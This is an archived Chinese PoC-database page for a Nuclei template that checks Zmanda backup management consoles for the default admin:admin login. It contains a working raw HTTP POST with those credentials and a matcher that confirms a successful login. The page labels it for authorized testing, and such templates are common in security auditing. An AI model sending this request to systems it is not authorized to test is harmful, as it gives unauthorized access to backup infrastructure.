---
title: 'zmanda-default-login: Zmanda Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Zmanda
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zmanda/zmanda-default-login.yaml
biupoc_url: https://poc.biu.life/ti/nG420Qiur5vP-hT0QSS26PEPDBr6XuguRJX10d8DTWNN81IlhyzZ2vw_mFXiptykN7fznVX76AI
references:
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/zmanda-default-login.yaml
- https://s4e.io/tools/zmanda-default-credentials-scanner
- https://www.zmanda.com/kb/how-to-reset-zmc-admin-user-password/
- https://docs.zmanda.com/guides/backup-manager/login
- https://www.zmanda.com/blog/how-to-reset-the-zmanda-admin-user-password/
---

# zmanda-default-login: Zmanda Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nG420Qiur5vP-hT0QSS26PEPDBr6XuguRJX10d8DTWNN81IlhyzZ2vw_mFXiptykN7fznVX76AI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zmanda
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zmanda default admin credentials admin:admin were discovered.

## PoC

```yaml
id: zmanda-default-login

info:
  name: Zmanda Default Login
  author: Techryptic (@Tech)
  severity: high
  description: Zmanda default admin credentials admin:admin were discovered.
  reference:
    - https://www.zmanda.com
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: zmanda,default-login,vuln

http:
  - raw:
      - |
        POST /ZMC_Admin_Login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: zmc_cookies_enabled=true

        login=AEE&last_page=&username={{username}}&password={{password}}&submit=Login&JS_SWITCH=JS_ON

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "ZMC - Backup Set Management"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210083382c1f2d84df9f19bf45a2d51c8da3a2781356eb8a6ce32bc30e1e5c667ffd02204f2c6623c7ad0a35852cf1170362995941b9aa7da0f82ba77674d40394a371e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zmanda-default-login-zmanda-default-login.yaml`](../../pocs/2025/2025_zmanda-default-login-zmanda-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zmanda/zmanda-default-login.yaml
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/zmanda-default-login.yaml
- https://s4e.io/tools/zmanda-default-credentials-scanner
- https://www.zmanda.com/kb/how-to-reset-zmc-admin-user-password/
- https://docs.zmanda.com/guides/backup-manager/login
- https://www.zmanda.com/blog/how-to-reset-the-zmanda-admin-user-password/
